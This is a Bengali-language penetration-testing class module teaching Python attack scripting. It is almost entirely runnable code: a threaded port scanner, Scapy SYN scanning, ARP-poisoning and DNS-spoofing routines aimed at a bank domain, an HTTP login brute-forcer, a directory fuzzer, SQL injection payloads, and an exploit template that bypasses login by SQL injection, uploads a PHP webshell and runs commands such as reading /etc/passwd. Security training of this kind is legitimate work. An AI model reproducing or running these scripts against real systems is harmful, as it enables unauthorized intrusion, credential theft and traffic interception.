# ক্লাস ০৬: Python Hacking — Sockets, Scapy, Requests, Exploit Scripting 🐍

> **লেভেল:** Intermediate | **সময়:** ৪ ঘণ্টা | **পূর্বশর্ত:** Python basics, networking basics

---

## 🎯 এই ক্লাসে যা শিখব

- Python sockets — raw network programming
- Scapy — packet crafting ও network attacks
- Requests + BeautifulSoup — web scraping ও attack
- Exploit scripting — CVE PoC লেখা
- Paramiko — SSH automation
- Concurrent threading — fast scanners
- argparse — professional CLI tools
- Real scripts: port scanner, banner grabber, web fuzzer

---

## 🔌 Python Sockets — Network Programming

```python
#!/usr/bin/env python3
"""Socket basics — হ্যাকারের জন্য"""

import socket
import threading

# ══════════════════════════════════════
# TCP CLIENT (connect করুন, data পাঠান)
# ══════════════════════════════════════
def tcp_client(host, port, data):
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.settimeout(5)  # 5 sec timeout
        try:
            s.connect((host, port))
            s.send(data.encode())
            response = s.recv(4096).decode(errors='replace')
            return response
        except socket.timeout:
            return None
        except ConnectionRefusedError:
            return None

# Banner grabbing
banner = tcp_client("10.10.10.1", 21, "")  # FTP banner
print(f"[*] FTP Banner: {banner}")

# ══════════════════════════════════════
# TCP SERVER (connection accept করুন)
# ══════════════════════════════════════
def start_server(port):
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(('0.0.0.0', port))
    server.listen(5)
    print(f"[*] Listening on 0.0.0.0:{port}")

    while True:
        client, addr = server.accept()
        print(f"[+] Connection from {addr}")
        client_thread = threading.Thread(target=handle_client, args=(client,))
        client_thread.start()

def handle_client(client_socket):
    with client_socket:
        while True:
            data = client_socket.recv(1024)
            if not data:
                break
            print(f"Received: {data.decode()}")
            client_socket.send(b"ACK\n")

# ══════════════════════════════════════
# UDP CLIENT
# ══════════════════════════════════════
def udp_client(host, port, data):
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.settimeout(3)
        s.sendto(data.encode(), (host, port))
        try:
            response, addr = s.recvfrom(4096)
            return response.decode()
        except socket.timeout:
            return None
```

### Multi-threaded Port Scanner

```python
#!/usr/bin/env python3
"""Fast port scanner with threading"""

import socket
import threading
import argparse
from queue import Queue
from datetime import datetime

# Thread-safe queue
port_queue = Queue()
open_ports = []
lock = threading.Lock()

def scan_port(host, port, timeout=1):
    """Single port scan"""
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.settimeout(timeout)
        try:
            result = s.connect_ex((host, port))
            if result == 0:
                # Banner grab
                try:
                    s.send(b"HEAD / HTTP/1.0\r\n\r\n")
                    banner = s.recv(1024).decode(errors='replace').strip()
                except:
                    banner = ""
                return True, banner
        except:
            pass
    return False, ""

def worker(host, timeout):
    """Worker thread"""
    while True:
        port = port_queue.get()
        if port is None:
            break
        is_open, banner = scan_port(host, port, timeout)
        if is_open:
            with lock:
                open_ports.append(port)
                service = get_service_name(port)
                print(f"  [+] {port}/tcp OPEN  {service}  {banner[:50]}")
        port_queue.task_done()

def get_service_name(port):
    """Common port → service name"""
    services = {
        21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP",
        53: "DNS", 80: "HTTP", 110: "POP3", 143: "IMAP",
        443: "HTTPS", 445: "SMB", 3306: "MySQL", 3389: "RDP",
        5432: "PostgreSQL", 6379: "Redis", 8080: "HTTP-Alt",
        27017: "MongoDB"
    }
    return services.get(port, "Unknown")

def main():
    parser = argparse.ArgumentParser(description='Python Port Scanner')
    parser.add_argument('host', help='Target host')
    parser.add_argument('-p', '--ports', default='1-1024',
                       help='Port range (e.g., 1-1024, or 80,443,8080)')
    parser.add_argument('-t', '--threads', type=int, default=100,
                       help='Number of threads (default: 100)')
    parser.add_argument('--timeout', type=float, default=1,
                       help='Timeout per port (default: 1s)')
    args = parser.parse_args()

    # Parse ports
    ports = []
    if '-' in args.ports:
        start, end = map(int, args.ports.split('-'))
        ports = range(start, end + 1)
    else:
        ports = [int(p) for p in args.ports.split(',')]

    print(f"\n[*] Scanning {args.host}")
    print(f"[*] Ports: {args.ports} | Threads: {args.threads}")
    print(f"[*] Started: {datetime.now().strftime('%H:%M:%S')}\n")

    # Start threads
    threads = []
    for _ in range(args.threads):
        t = threading.Thread(target=worker, args=(args.host, args.timeout))
        t.daemon = True
        t.start()
        threads.append(t)

    # Queue ports
    for port in ports:
        port_queue.put(port)

    # Wait for completion
    port_queue.join()

    # Stop threads
    for _ in range(args.threads):
        port_queue.put(None)

    print(f"\n[*] Scan complete! Open ports: {sorted(open_ports)}")

if __name__ == "__main__":
    main()

# Usage:
# python3 scanner.py 10.10.10.1 -p 1-65535 -t 500 --timeout 0.5
```

---

## 📦 Scapy — Packet Crafting

```python
#!/usr/bin/env python3
"""Scapy — packet level attacks"""

from scapy.all import *
import sys

# ══════════════════════════════════════
# BASIC PACKET CRAFTING
# ══════════════════════════════════════

# Simple ping
packet = IP(dst="8.8.8.8") / ICMP()
response = sr1(packet, timeout=2, verbose=0)
if response:
    print(f"[+] {response[IP].src} is alive")

# TCP SYN packet
syn = IP(dst="10.10.10.1") / TCP(dport=80, flags="S")
response = sr1(syn, timeout=2, verbose=0)
if response and response[TCP].flags == "SA":  # SYN-ACK
    print("[+] Port 80 is OPEN")

# ══════════════════════════════════════
# SYN SCANNER (stealth)
# ══════════════════════════════════════
def syn_scan(target, ports):
    print(f"[*] SYN scanning {target}")
    open_ports = []

    ans, _ = sr(
        [IP(dst=target) / TCP(dport=port, flags="S") for port in ports],
        timeout=2,
        verbose=0
    )

    for sent, received in ans:
        if received[TCP].flags == "SA":  # SYN-ACK = open
            open_ports.append(received[TCP].sport)
            print(f"  [+] {received[TCP].sport}/tcp OPEN")

    return open_ports

# UDP scanner
def udp_scan(target, port):
    packet = IP(dst=target) / UDP(dport=port) / DNS(rd=1, qd=DNSQR(qname="test.com"))
    response = sr1(packet, timeout=2, verbose=0)
    if response:
        if response.haslayer(UDP):
            print(f"[+] Port {port}/udp OPEN")
        elif response.haslayer(ICMP) and response[ICMP].type == 3:
            print(f"[-] Port {port}/udp CLOSED")

# ══════════════════════════════════════
# ARP POISONING (MITM)
# ══════════════════════════════════════
def arp_poison(victim_ip, gateway_ip, interval=2):
    """ARP cache poisoning — authorized networks only!"""

    victim_mac = getmacbyip(victim_ip)
    gateway_mac = getmacbyip(gateway_ip)
    attacker_mac = get_if_hwaddr("eth0")

    print(f"[*] Poisoning: victim={victim_ip} ({victim_mac})")
    print(f"[*] Gateway: {gateway_ip} ({gateway_mac})")

    # Enable IP forwarding
    import os
    os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")

    try:
        while True:
            # Victim-কে বলুন: gateway এর MAC আমার
            send(ARP(op=2, pdst=victim_ip, hwdst=victim_mac,
                     psrc=gateway_ip, hwsrc=attacker_mac), verbose=0)
            # Gateway-কে বলুন: victim এর MAC আমার
            send(ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac,
                     psrc=victim_ip, hwsrc=attacker_mac), verbose=0)
            time.sleep(interval)
    except KeyboardInterrupt:
        # Restore ARP tables
        print("\n[*] Restoring ARP tables...")
        send(ARP(op=2, pdst=victim_ip, hwdst=victim_mac,
                 psrc=gateway_ip, hwsrc=gateway_mac), count=5, verbose=0)
        send(ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac,
                 psrc=victim_ip, hwsrc=victim_mac), count=5, verbose=0)

# ══════════════════════════════════════
# DNS SPOOFING (after ARP poison)
# ══════════════════════════════════════
def dns_spoof(pkt, spoof_ip="10.10.14.1", target_domain="bank.com"):
    """Intercept DNS requests and spoof responses"""
    if pkt.haslayer(DNS) and pkt[DNS].qr == 0:  # DNS query
        queried_domain = pkt[DNS].qd.qname.decode().rstrip('.')

        if target_domain in queried_domain:
            print(f"[*] Spoofing DNS for {queried_domain} → {spoof_ip}")

            # Craft spoofed response
            spoofed = (
                IP(src=pkt[IP].dst, dst=pkt[IP].src) /
                UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport) /
                DNS(
                    id=pkt[DNS].id,
                    qr=1,  # Response
                    aa=1,  # Authoritative
                    qd=pkt[DNS].qd,
                    an=DNSRR(rrname=pkt[DNS].qd.qname, ttl=10, rdata=spoof_ip)
                )
            )
            send(spoofed, verbose=0)

# Start sniffing
# sniff(filter="udp port 53", prn=dns_spoof, store=0)

# ══════════════════════════════════════
# PCAP ANALYSIS
# ══════════════════════════════════════
def analyze_pcap(filename):
    packets = rdpcap(filename)
    print(f"[*] Total packets: {len(packets)}")

    for pkt in packets:
        if pkt.haslayer(Raw):
            raw_data = pkt[Raw].load
            # Check for credentials in plaintext
            for keyword in [b'password', b'passwd', b'login', b'user']:
                if keyword.lower() in raw_data.lower():
                    print(f"[!] Credential found: {repr(raw_data[:200])}")
```

---

## 🌐 Requests — Web Attack Automation

```python
#!/usr/bin/env python3
"""Web attack automation with requests"""

import requests
import sys
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor

# Session maintain করুন (cookies auto-handle)
session = requests.Session()
session.headers.update({
    'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
    'Accept': 'text/html,application/xhtml+xml',
})

# ══════════════════════════════════════
# LOGIN BRUTE FORCE
# ══════════════════════════════════════
def brute_force_login(url, username, wordlist_path, fail_string):
    """HTTP form brute force"""
    with open(wordlist_path, 'r', errors='ignore') as f:
        passwords = f.read().splitlines()

    print(f"[*] Brute forcing {url} with {len(passwords)} passwords")

    for i, password in enumerate(passwords):
        data = {
            'username': username,
            'password': password,
            'submit': 'Login'
        }
        try:
            r = session.post(url, data=data, timeout=10, allow_redirects=True)
            if fail_string not in r.text:
                print(f"\n[+] SUCCESS! Password: {password}")
                return password
            if i % 100 == 0:
                print(f"[*] Tried {i}/{len(passwords)}: {password}", end='\r')
        except requests.exceptions.RequestException as e:
            pass

    print("\n[-] Password not found")
    return None

# ══════════════════════════════════════
# DIRECTORY FUZZING
# ══════════════════════════════════════
def dir_fuzz(base_url, wordlist, extensions=['', '.php', '.html', '.txt'],
             threads=50, success_codes=[200, 301, 302, 403]):
    """Web directory fuzzer"""

    with open(wordlist, 'r', errors='ignore') as f:
        words = [w.strip() for w in f.readlines() if w.strip()]

    found = []

    def check_path(combo):
        word, ext = combo
        url = f"{base_url.rstrip('/')}/{word}{ext}"
        try:
            r = session.get(url, timeout=5, allow_redirects=False)
            if r.status_code in success_codes:
                print(f"  [{r.status_code}] {url}")
                found.append((r.status_code, url))
        except:
            pass

    combos = [(w, e) for w in words for e in extensions]
    print(f"[*] Fuzzing {base_url} | {len(combos)} combinations | {threads} threads")

    with ThreadPoolExecutor(max_workers=threads) as executor:
        executor.map(check_path, combos)

    return found

# ══════════════════════════════════════
# SQL INJECTION TESTING
# ══════════════════════════════════════
def test_sqli(url, param, payloads=None):
    """Basic SQL injection detection"""
    if payloads is None:
        payloads = [
            "'",
            "''",
            "' OR '1'='1",
            "' OR '1'='1'--",
            "' OR 1=1--",
            "\" OR \"1\"=\"1",
            "1' AND SLEEP(5)--",
            "1; SELECT SLEEP(5)--",
        ]

    error_patterns = [
        'SQL syntax', 'mysql_fetch', 'ORA-', 'SQLite',
        'pg_query', 'sqlite_query', 'SQLITE_ERROR',
        'Warning: mysql', 'Microsoft OLE DB'
    ]

    original_response = session.get(url)
    original_length = len(original_response.text)

    for payload in payloads:
        params = {param: payload}
        import time
        start = time.time()
        r = session.get(url, params=params, timeout=15)
        elapsed = time.time() - start

        # Check for SQL errors
        for error in error_patterns:
            if error.lower() in r.text.lower():
                print(f"[!] SQL ERROR detected with: {payload}")
                break

        # Time-based blind
        if elapsed > 4:
            print(f"[!] TIME DELAY detected ({elapsed:.1f}s) with: {payload}")

        # Response length change
        if abs(len(r.text) - original_length) > 100:
            print(f"[+] Response changed significantly with: {payload}")

# ══════════════════════════════════════
# CSRF TOKEN BYPASS SCRIPT
# ══════════════════════════════════════
def csrf_aware_request(url, data):
    """Auto-extract and use CSRF token"""
    # First, get the CSRF token
    r = session.get(url.rsplit('/', 1)[0] + '/')
    soup = BeautifulSoup(r.text, 'html.parser')

    # Find CSRF token (common names)
    csrf_token = None
    for name in ['csrf_token', 'csrfmiddlewaretoken', 'authenticity_token',
                 '_token', 'csrf', '__RequestVerificationToken']:
        token_input = soup.find('input', {'name': name})
        if token_input:
            csrf_token = token_input.get('value')
            break

    if csrf_token:
        data[name] = csrf_token
        print(f"[*] CSRF token: {csrf_token[:20]}...")

    return session.post(url, data=data)

# ══════════════════════════════════════
# SUBDOMAIN FINDER
# ══════════════════════════════════════
def subdomain_enum(domain, wordlist, threads=100):
    """Fast subdomain enumeration"""
    with open(wordlist) as f:
        subdomains = [l.strip() for l in f if l.strip()]

    found = []

    def check_subdomain(sub):
        url = f"https://{sub}.{domain}"
        try:
            r = requests.get(url, timeout=3, verify=False,
                           allow_redirects=False)
            print(f"  [+] {sub}.{domain} [{r.status_code}]")
            found.append(f"{sub}.{domain}")
        except:
            pass

    with ThreadPoolExecutor(max_workers=threads) as executor:
        executor.map(check_subdomain, subdomains)

    return found
```

---

## 🔓 CVE Exploit Script Template

```python
#!/usr/bin/env python3
"""
CVE-XXXX-XXXXX — [Vulnerability Name]
Affected: Application X version < Y.Z
Author: Your Name
"""

import requests
import argparse
import sys

def check_vulnerable(url):
    """Verify target is vulnerable"""
    try:
        r = requests.get(f"{url}/version", timeout=5)
        version = r.json().get('version', '')
        # Check version
        major, minor = map(int, version.split('.')[:2])
        if major < 2 or (major == 2 and minor < 5):
            return True, version
        return False, version
    except Exception as e:
        return False, str(e)

def exploit(url, command):
    """Main exploit function"""
    # Step 1: Authentication bypass
    auth_payload = {
        'username': "admin' OR '1'='1'--",
        'password': 'anything'
    }
    s = requests.Session()
    r = s.post(f"{url}/login", data=auth_payload, timeout=10)
    if 'Welcome' not in r.text:
        print("[-] Auth bypass failed")
        return False

    # Step 2: RCE via file upload
    webshell = f"<?php system($_GET['cmd']); ?>"
    files = {'config': ('config.php', webshell, 'application/php')}
    r = s.post(f"{url}/admin/upload", files=files)
    if r.status_code != 200:
        print("[-] Upload failed")
        return False

    # Step 3: Execute command
    r = s.get(f"{url}/uploads/config.php", params={'cmd': command})
    print(f"[+] Command output:\n{r.text.strip()}")
    return True

def main():
    parser = argparse.ArgumentParser(description='CVE-XXXX-XXXXX PoC')
    parser.add_argument('url', help='Target URL (e.g., http://target.com)')
    parser.add_argument('-c', '--command', default='id',
                       help='Command to execute (default: id)')
    args = parser.parse_args()

    print(f"[*] Target: {args.url}")

    vulnerable, version = check_vulnerable(args.url)
    if not vulnerable:
        print(f"[-] Target version {version} may not be vulnerable")
        sys.exit(1)

    print(f"[+] Target is vulnerable (version: {version})")
    print(f"[*] Exploiting...")
    exploit(args.url, args.command)

if __name__ == "__main__":
    main()

# Usage:
# python3 exploit.py http://target.com -c "cat /etc/passwd"
```

---

## 🎩 Pro Tips

```python
# Tip 1: Requests session + retry
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

session = requests.Session()
retry = Retry(total=3, backoff_factor=0.5)
adapter = HTTPAdapter(max_retries=retry)
session.mount("http://", adapter)
session.mount("https://", adapter)

# Tip 2: Progress bar with tqdm
from tqdm import tqdm
for word in tqdm(wordlist, desc="Fuzzing", unit="req"):
    # ...

# Tip 3: Colored output
from colorama import Fore, Style, init
init()
print(f"{Fore.GREEN}[+] Found!{Style.RESET_ALL}")
print(f"{Fore.RED}[-] Failed{Style.RESET_ALL}")

# Tip 4: Proxy route through Burp
proxies = {"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"}
r = requests.get(url, proxies=proxies, verify=False)
# Burp-এ request দেখতে পাবেন!

# Tip 5: Cookie from browser
# Browser → F12 → Application → Cookies → Copy
cookies = {'session': 'YOUR_SESSION_COOKIE_HERE'}
r = requests.get(url, cookies=cookies)
```

---

## ✅ চেকলিস্ট

- [ ] Python socket দিয়ে TCP client/server বানিয়েছি
- [ ] Multi-threaded port scanner লিখেছি
- [ ] Scapy দিয়ে SYN scan করেছি
- [ ] Requests দিয়ে login brute force script বানিয়েছি
- [ ] Directory fuzzer Python-এ লিখেছি
- [ ] একটি CVE exploit template বানিয়েছি
- [ ] Burp proxy দিয়ে requests debug করেছি
